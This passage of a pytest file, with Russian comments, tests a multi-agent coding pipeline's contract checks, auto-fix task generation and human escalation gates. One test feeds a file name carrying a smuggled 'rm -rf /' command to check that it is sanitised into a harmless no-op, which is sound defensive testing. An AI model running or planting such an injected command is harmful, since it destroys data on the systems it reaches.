        _ctask("T2", "grep -q get_session app/db.py", ["T1"]),
        _ctask("T3", "pytest -q tests/test_api.py", ["T2"]),
    )
    assert dependency_gaps(graph) == []
    assert contract_feedback(graph) == ""


def test_independent_files_are_not_contracts():
    graph = _cgraph(
        _ctask("T1", "test -f index.html"),
        _ctask("T2", "test -f css/style.css"),
    )
    assert dependency_gaps(graph) == []


def test_autofix_task_is_not_a_contract_gap():
    """real-10: фикс наследует test_spec цели — это не «разрыв контракта».

    Такие задачи давали 10 фантомных разрывов (contracts 0.62), хотя ребро
    `depends_on` тут поставило бы планировщик в тупик: цель фикса в статусе
    `failed`, а `Task.is_ready()` признаёт только `done`.
    """
    graph = _cgraph(
        _ctask("T1", "python -m pytest -q tests/test_auth.py"),
        _ctask("T2", "python -m pytest -q tests/test_notifier.py", ["T1"]),
    )
    report = VerificationReport(
        project_id="p1",
        verdict="failed",
        findings=[Finding(
            area="functional",
            severity="critical",
            title="Критерий приёмки не выполнен",
            task_id="T1",
        )],
    )
    fixes = fix_tasks_from_report(graph, report, round_no=1)
    assert [f.fixes for f in fixes] == ["T1"]
    graph.tasks.extend(fixes)

    assert dependency_gaps(graph) == []
    assert contract_feedback(graph) == ""


def test_legacy_autofix_title_is_not_a_contract_gap():
    """Графы, сохранённые до поля Task.fixes, узнаём по заголовку задачи."""
    fix = _ctask("T3", "python -m pytest -q tests/test_auth.py")
    fix.title = "Авто-фикс (раунд 2): Критерий приёмки не выполнен"
    graph = _cgraph(_ctask("T1", "python -m pytest -q tests/test_auth.py"), fix)

    assert dependency_gaps(graph) == []


def test_fix_task_does_not_own_files_for_the_plan():
    """Фикс не становится «владельцем» файла: план за него не должен платить."""
    fix = _ctask("T3", "python -m pytest -q tests/test_new.py")
    fix.fixes = "T1"
    graph = _cgraph(
        _ctask("T1", "test -f app/db.py"),
        fix,
        _ctask("T4", "python -m pytest -q tests/test_new.py"),
    )

    assert dependency_gaps(graph) == []


def test_declared_contract_file_must_exist(tmp_path):
    graph = _cgraph(
        _ctask("T1", "test -f app/db.py"),
        contracts=["app/db.py: get_session() -> Session", "POST /api/plans -> 201 {plan_id}"],
    )
    assert declared_files(graph.contracts) == ["app/db.py"]
    assert missing_contract_files(graph, tmp_path) == ["app/db.py"]

    (tmp_path / "app").mkdir()
    (tmp_path / "app" / "db.py").write_text("def get_session():\n    ...\n", encoding="utf-8")
    assert missing_contract_files(graph, tmp_path) == []


def test_verifier_reports_missing_contract_file(tmp_path):
    """Контракт плана без файла — блокирующая находка верификатора."""
    graph = _cgraph(
        _ctask("T1", "test -f app/db.py"),
        contracts=["app/db.py: get_session() -> Session"],
    )
    verifier = IndependentVerifier(
        _AuditLLM(SpecAudit(matches_idea=True, gaps=[])), workdir=tmp_path,
    )
    report = VerificationReport(project_id="p1")
    verifier._check_contracts(report, graph)

    blocking = report.blocking_findings()
    assert any("Контракт плана не реализован" in f.title for f in blocking)
    assert any(f.file == "app/db.py" for f in blocking)
    assert "spec:contracts" in report.checks_run


def test_planner_prompt_requires_contracts():
    council = PlanningCouncil(llm=SimpleNamespace())  # type: ignore[arg-type]
    prompt = council._architect_prompt(_idea([]), None, "", None)
    assert "КОНТРАКТЫ МЕЖДУ ЗАДАЧАМИ" in prompt
    assert "TaskGraph.contracts" in prompt


def test_planner_critic_reports_contract_gap_in_mock():
    llm = SimpleNamespace(settings=SimpleNamespace(llm_backend="mock"))
    council = PlanningCouncil(llm=llm)  # type: ignore[arg-type]
    draft = _cgraph(
        _ctask("T1", "test -f app/db.py"),
        _ctask("T2", "grep -q get_session app/db.py"),
    )
    feedback = council._criticize(
        SimpleNamespace(),  # type: ignore[arg-type]
        _idea([]),
        draft,
    )
    assert "НАРУШЕНЫ КОНТРАКТЫ" in feedback
    assert "app/db.py" in feedback


# ----------------------------------------------- авто-фикс (lever 7)


def _finding(
    title: str = "CI проекта красный (syntax)",
    severity: str = "error",
    file: str = "",
) -> Finding:
    return Finding(
        area="functional", severity=severity, title=title, detail="подробности", file=file,
    )


def _report(*findings: Finding) -> VerificationReport:
    report = VerificationReport(project_id="p1")
    report.findings.extend(findings)
    return report.compute_verdict()


def _fix_graph() -> TaskGraph:
    return _cgraph(_ctask("T1", "test -f app/db.py"), _ctask("T2", "test -f app/main.py"))


def test_blocking_findings_become_fix_tasks():
    """Провал верификации -> задачи для исполнителя, а не «нужен человек»."""
    report = _report(
        _finding(file="app/db.py"),
        _finding(title="мелкое замечание", severity="warning"),
    )
    tasks = fix_tasks_from_report(_fix_graph(), report, round_no=1)

    assert len(tasks) == 1, "предупреждение не должно превращаться в задачу"
    task = tasks[0]
    assert task.task_id == "T3", "нумерация продолжает граф"
    assert task.depends_on == []
    assert task.assigned_tier == "free"
    assert "Авто-фикс (раунд 1)" in task.title
    assert task.test_spec == "test -f app/db.py"
    assert spec_problems(task.test_spec) == [], "test_spec фикса — из allowlist"


def test_fix_tasks_are_capped_and_deduped():
    """Пять одинаковых находок -> одна задача; десять разных -> не больше MAX_FIX_TASKS."""
    same = [_finding(file="app/db.py") for _ in range(5)]
    assert len(fix_tasks_from_report(_fix_graph(), _report(*same))) == 1

    many = [_finding(title=f"поломка {i}", file=f"app/m{i}.py") for i in range(10)]
    tasks = fix_tasks_from_report(_fix_graph(), _report(*many))
    assert len(tasks) == MAX_FIX_TASKS
    assert [t.task_id for t in tasks] == ["T3", "T4", "T5"]


def test_passed_report_has_nothing_to_fix():
    report = _report(_finding(title="замечание", severity="warning"))
    assert report.verdict == "passed"
    assert fix_tasks_from_report(_fix_graph(), report) == []


def test_fix_spec_is_always_executable():
    """Путь с пробелом/мусором не попадает в shell — остаётся безопасный no-op."""
    assert spec_for_finding(_finding(file="app/db.py")) == "test -f app/db.py"
    assert spec_for_finding(_finding(file="")) == "test -d ."
    assert spec_for_finding(_finding(file="app/my file.py")) == "test -d ."
    assert spec_for_finding(_finding(file="app/x.py; rm -rf /")) == "test -d ."


def test_route_after_execution_runs_pending_fix_before_failed_task():
    """Упавшая задача не должна съедать очередь: свежий фикс — первым."""
    from factory.graph.builder import FactoryGraph

    graph = _cgraph(_ctask("T1", "test -f app/db.py"), _ctask("T9", "test -f app/db.py"))
    router = FactoryGraph.__new__(FactoryGraph)

    with_pending = {
        "task_graph": graph.model_dump(),
        "project_state": {
            "project_id": graph.project_id,
            "tasks": {"T1": {"status": "failed"}, "T9": {"status": "pending"}},
        },
    }
    assert router._route_after_execution(with_pending) == "execution"

    nothing_left = {
        "task_graph": graph.model_dump(),
        "project_state": {
            "project_id": graph.project_id,
            "tasks": {"T1": {"status": "failed"}, "T9": {"status": "done"}},
        },
    }
    assert router._route_after_execution(nothing_left) == "qa"


@pytest.fixture()
def graph_env(tmp_path):
    """Граф в mock-режиме: нужен для вызова verification_node с реальными зависимостями."""
    import os

    os.environ["FACTORY_ENV"] = "test"
    os.environ["FACTORY_LLM_BACKEND"] = "mock"
    os.environ["FACTORY_AUTO_APPROVE_GATES"] = "true"
    os.environ["FACTORY_VERIFICATION_ENABLED"] = "true"
    os.environ["FACTORY_CHECKPOINT_DB_PATH"] = str(tmp_path / "ckpt.sqlite3")
    os.environ["FACTORY_WORKDIR_ROOT"] = str(tmp_path / "projects")
    os.environ["FACTORY_GATES_DIR"] = str(tmp_path / "gates")

    from factory.config import get_settings

    get_settings.cache_clear()
    yield tmp_path
    for key in (
        "FACTORY_ENV", "FACTORY_LLM_BACKEND", "FACTORY_AUTO_APPROVE_GATES",
        "FACTORY_VERIFICATION_ENABLED", "FACTORY_CHECKPOINT_DB_PATH",
        "FACTORY_WORKDIR_ROOT", "FACTORY_GATES_DIR",
    ):
        os.environ.pop(key, None)
    get_settings.cache_clear()


def _verification_state(graph: TaskGraph, pid: str, **extra) -> dict:
    runs = {t.task_id: TaskRunState(status="done") for t in graph.tasks}
    return {
        "project_id": pid,
        "task_graph": graph.model_dump(),
        "project_state": ProjectState.from_tasks(pid, runs).model_dump(),
        "exec_results": [],
        **extra,
    }


def test_verification_failure_revives_task_not_gate(graph_env):
    """Провал верификации: незавершённая задача возвращается в очередь, а не в «нужен человек».

    Инцидент real-9: находка «test_spec задачи не проходит» превращалась в новую
    задачу «Авто-фикс (раунд 1)» с `test_spec = test -d .` — она физически не
    могла создать нужный файл, а исходная задача так и оставалась done.
    """
    from factory.graph.builder import create_factory_graph
    from factory.graph.nodes import verification_node

    g = create_factory_graph()
    try:
        pid = "autofix1"
        (Path(g.settings.workdir_root) / pid).mkdir(parents=True, exist_ok=True)
        graph = _cgraph(_ctask("T1", "test -f app/db.py"))
        out = verification_node(_verification_state(graph, pid), g.deps)

        assert not out.get("verification_gate_id"), "человека зовут только после раундов фикса"
        assert out["autofix_rounds"] == 1
        assert out["verification_attempts"] == 0, "новый раунд — свежий бюджет попыток"
        tasks = TaskGraph.model_validate(out["task_graph"]).tasks
        assert [t.task_id for t in tasks] == ["T1"], "задача-пустышка не создаётся"
        assert out["project_state"]["tasks"]["T1"]["status"] == "pending", "T1 снова в очереди"
        assert any("revive T1" in line for line in out["audit_log"])
    finally:
        g.close()


def test_verification_failure_creates_fix_task_with_real_spec(graph_env):
    """Настоящая находка (контракт/файл) по-прежнему становится задачей-фиксом.

    `test_spec` фикса берётся из исходной задачи (или из файла находки), а не
    всегда `test -d .`: иначе фикс «проходит» правкой state.json, ничего не создав.
    """
    from factory.graph.builder import create_factory_graph
    from factory.graph.nodes import verification_node

    g = create_factory_graph()
    try:
        pid = "autofix3"
        (Path(g.settings.workdir_root) / pid).mkdir(parents=True, exist_ok=True)
        graph = _cgraph(
            _ctask("T1", "test -f app/db.py"),
            contracts=["app/db.py: get_session()"],
        )
        out = verification_node(_verification_state(graph, pid), g.deps)

        tasks = TaskGraph.model_validate(out["task_graph"]).tasks
        assert [t.task_id for t in tasks] == ["T1", "T2"], "находка о контракте -> задача-фикс"
        fix = tasks[1]
        assert "Контракт плана не реализован" in fix.title
        assert fix.test_spec == "test -f app/db.py", "спека фикса проверяет суть"
        statuses = out["project_state"]["tasks"]
        assert statuses["T1"]["status"] == "pending", "исходная задача тоже вернулась в очередь"
        assert statuses["T2"]["status"] == "pending"
        audit = [line for line in out["audit_log"] if "autofix round" in line]
        assert audit and "revive T1" in audit[0] and "T2" in audit[0]
    finally:
        g.close()


def test_verification_escalates_when_autofix_rounds_exhausted(graph_env):
    from factory.graph.builder import create_factory_graph
    from factory.graph.nodes import verification_node

    g = create_factory_graph()
    try:
        # L30: авто-раунд по УЖЕ ОДОБРЕННОЙ эскалации проверяется отдельно
        # (tests/test_escalation_continue.py). Здесь важна ветка остановки:
        # бюджет авто-раундов 0 -> гейт остаётся в состоянии, поток стоит.
        g.deps.escalation_auto_rounds = 0
        pid = "autofix2"
        (Path(g.settings.workdir_root) / pid).mkdir(parents=True, exist_ok=True)
        graph = _cgraph(_ctask("T1", "test -f app/db.py"))
        state = _verification_state(
            graph, pid, autofix_rounds=g.settings.autofix_max_rounds,
        )
        out = verification_node(state, g.deps)

        assert out.get("verification_gate_id"), "раунды кончились — нужен человек"
        assert out["verification_report"]["verdict"] == "escalated"
        assert "autofix_rounds" not in out
    finally:
        g.close()


def test_repeated_verification_escalation_reuses_one_gate(graph_env):
    """Два цикла верификации подряд не плодят HUMAN_ESCALATION-гейты (L18).

    Инцидент real-10: 81 файл в data/real/gates — по гейту на каждый цикл
    верификации. Владелец видел десятки «ждут решения» по одному проекту и не
    понимал, какое решение актуально.
    """
    from factory.graph.builder import create_factory_graph
    from factory.graph.nodes import verification_node

    g = create_factory_graph()
    try:
        g.deps.escalation_auto_rounds = 0  # см. L30 в тесте выше
        pid = "autofix4"
        (Path(g.settings.workdir_root) / pid).mkdir(parents=True, exist_ok=True)
        graph = _cgraph(_ctask("T1", "test -f app/db.py"))
        state = _verification_state(
            graph, pid, autofix_rounds=g.settings.autofix_max_rounds,
        )
        first = verification_node(state, g.deps)
        second = verification_node(state, g.deps)

        assert first["verification_gate_id"], "раунды кончились — нужен человек"
        assert first["verification_gate_id"] == second["verification_gate_id"], (
            "повторная эскалация переоткрывает тот же гейт, а не создаёт новый"
        )
        gates = [
            item for item in g.deps.gates.list_gates(project_id=pid)
            if item.gate_type.value == "human_escalation"
        ]
        assert len(gates) == 1, "на проект — один гейт эскалации (L38: проект = поток)"
        assert g.deps.gates.list_gates(project_id=graph.project_id) == [], (
            "гейт эскалации не уезжает в проект-слаг идеи"
        )
        assert gates[0].escalations == 1, "повтор зафиксирован в аудите гейта"
        files = list(Path(g.settings.gates_dir).glob("*.json"))
        assert len(files) == 1, f"на диске один файл гейта, а не {len(files)}"
    finally:
        g.close()
